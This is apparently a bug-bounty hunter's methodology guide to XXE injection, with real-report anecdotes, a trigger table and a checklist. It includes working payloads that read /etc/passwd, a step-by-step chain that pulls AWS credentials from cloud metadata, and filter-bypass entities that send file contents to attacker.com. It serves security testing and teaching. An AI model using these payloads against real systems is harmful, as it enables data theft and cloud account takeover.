# 📄 XXE — XML External Entity Injection

XML parsers that resolve external entities let attackers read local files, perform SSRF, and exfiltrate data out-of-band. Modern apps still parse XML in file uploads (SVG, DOCX, XLSX), SOAP endpoints, SAML flows, and sitemap imports — making XXE alive and well despite JSON dominance.

## Triggers — What to Look For

- **File upload accepting SVG, DOCX, XLSX, XML, RSS, XHTML** — any format that's XML under the hood
- **SOAP/WSDL endpoints** — older APIs still using XML-RPC or SOAP
- **SAML SSO implementations** — the entire auth flow is XML-based
- **Content-Type accepts `application/xml` or `text/xml`** — even on endpoints that default to JSON
- **Sitemap/RSS import features** — "Add your feed URL" or "Import sitemap"
- **PDF generation from user-controlled HTML/XML** — server-side renderers (wkhtmltopdf, Apache FOP)

## Mind Training — Patterns from Real Bugs

1. **"What if I change Content-Type from JSON to XML?"** → Antti Levomäki found XXE in Yahoo by switching `Content-Type: application/json` to `application/xml` and sending XML body. The parser was enabled but never intended to be used. ($10,000 — Yahoo)

2. **"SVG is just XML with a different extension"** → Researcher uploaded SVG avatar containing `<!ENTITY xxe SYSTEM "file:///etc/passwd">` — the image processing pipeline parsed entities before rasterizing. (CVE-2023-23924 — multiple platforms, $5,000+)

3. **"DOCX files are ZIP archives containing XML"** → Abdul Haq Khokhar uploaded a DOCX with malicious `[Content_Types].xml` to a resume parser. The server extracted and parsed the XML, leaking `/etc/hostname`. ($4,000 — HackerOne private program)

4. **"XLSX import for bulk data = XXE goldmine"** → Ben Sadeghipour found that "Import spreadsheet" features using Apache POI or similar libraries resolved entities in `xl/sharedStrings.xml` inside XLSX files. ($3,500 — Shopify)

5. **"Blind XXE via parameter entities when direct fails"** → When direct entity expansion is blocked, use `<!ENTITY % xxe SYSTEM "http://attacker.com/collect?d=%file;">` with a DTD hosted externally. The data arrives as DNS/HTTP request to your server. (Nicolas Grégoire — multiple $2,000-$8,000 reports)

6. **"SAML Response is XML → XXE in SSO"** → Researchers injected XXE payloads into SAML assertions before signature validation. If the XML parser resolves entities before verifying the signature, you get pre-auth file read. (CVE-2018-0489 — Shibboleth, Critical)

7. **"Error-based XXE to exfil data in error messages"** → When OOB is blocked, trigger a parse error referencing a nonexistent file with the stolen data as the filename: `file:///nonexist/%file-content;` — the error message leaks the data. (Arseniy Sharoglazov technique)

8. **"XXE in PDF generation via HTML injection"** → Injecting `<link href="http://attacker.com/xxe.dtd">` or XML processing instructions into HTML that gets rendered to PDF server-side. wkhtmltopdf and Prince XML both vulnerable. ($7,500 — Uber via Pratik Shah)

9. **"XXE → SSRF → Cloud metadata = Critical"** → Instead of reading files, use XXE to hit `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and steal AWS keys. Turns a "file read" into full cloud compromise. (Multiple researchers, $15,000+ payouts)

10. **"Sitemap import parses the XML, not just the URLs"** → "Add sitemap URL" features fetch and parse the XML. Host a malicious sitemap with XXE on your server. The app fetches it and the parser resolves your entities. ($2,500 — SEO tool programs)


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| SVG file upload | XXE via ENTITY declaration in XML | CVE-2023-23924, $5,000+ |
| DOCX/XLSX file import | XXE in ZIP-extracted XML files | Shopify (2019), $3,500 |
| SOAP/WSDL endpoint | XXE in XML body | Multiple programs |
| SAML SSO response | XXE before signature validation | CVE-2018-0489, Shibboleth |
| Content-Type: application/xml accepted | XXE even when default is JSON | Yahoo (2016), $10,000 |
| PDF generation from HTML | XXE via XML processing instructions | Uber (2019), $7,500 |
| Sitemap import feature | XXE via hosted malicious sitemap XML | SEO tools (2023) |
| RSS feed reader | XXE via external entity in feed | Multiple programs |

## Real-World Attack Flow: XXE to SSRF to Cloud Metadata

```
Step 1: Switch Content-Type to XML and test
Request:
POST /api/import
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/collab">
]>
<root>&xxe;</root>

Check Burp Collaborator for HTTP/DNS callback -> XXE confirmed

Step 2: Read local file
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
-> Response includes /etc/passwd contents

Step 3: SSRF to cloud metadata
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&xxe;</root>
-> Returns AWS IAM role name

Step 4: Extract cloud credentials
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/ADMIN-ROLE">
-> Returns AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN
```

## Bypass Techniques

| Blocked | Bypass technique | Payload |
|:---|:---|:---|
| Direct entity expansion | Parameter entity + external DTD | `<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY exfil SYSTEM 'http://attacker.com/?x=%file;'>">%eval;%exfil;` |
| File read blocked | Error-based exfiltration | `<!ENTITY file SYSTEM "file:///nonexistent/%file;">` (error leaks data) |
| Outbound HTTP blocked | OOB via DNS | `<!ENTITY % exfil SYSTEM "http://data.attacker.com/">` + DTD hosted externally |
| Entity expansion denied | Blind XXE via parameter entities | Host DTD on attacker server, use `%remote;` to include |
| XXE in DOCTYPE blocked | Use SVG with XInclude | `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/>` |

## Validation Checklist

- [ ] **Canary test**: Submit XML with external entity pointing to your Burp Collaborator/interactsh — confirm DNS or HTTP callback
- [ ] **File read proof**: Read a known-path file like `/etc/hostname` (Linux) or `C:\Windows\win.ini` (Windows) — show contents in response or OOB
- [ ] **Rule out WAF interference**: If direct entity blocked, test parameter entities with external DTD
- [ ] **Demonstrate impact beyond self-read**: Show SSRF to internal services, or read sensitive config files (database.yml, .env, web.config)
- [ ] **Confirm it's not a self-XSS equivalent**: The XML must be processed server-side, not just reflected back

## Escalation Paths

- **File Read → Credential Harvest**: Read `/etc/shadow`, `~/.aws/credentials`, `.env` files, `wp-config.php` → pivot to full compromise
- **XXE → SSRF → Cloud Metadata**: Hit `169.254.169.254` to steal IAM credentials → full AWS/GCP/Azure account takeover
- **XXE → SSRF → Internal Network Scan**: Use XXE to port-scan internal hosts and access admin panels not exposed to internet
- **Blind XXE → OOB Data Exfil**: Even without response reflection, exfiltrate data line-by-line via DNS or HTTP to attacker-controlled server
- **XXE → DoS via Billion Laughs**: Exponential entity expansion (`<!ENTITY lol9 "&lol8;&lol8;&lol8;">...`) to crash the parser — useful as secondary finding

## NEXT — Related Classes

- **→ 05-ssrf.md** — XXE is often the gateway to SSRF; same escalation to cloud metadata
- **→ 08-file-upload.md** — SVG/DOCX/XLSX upload is the most common XXE entry point
- **→ 06-sqli.md** — Some XXE `kid` parameter injections chain into SQLi for key retrieval
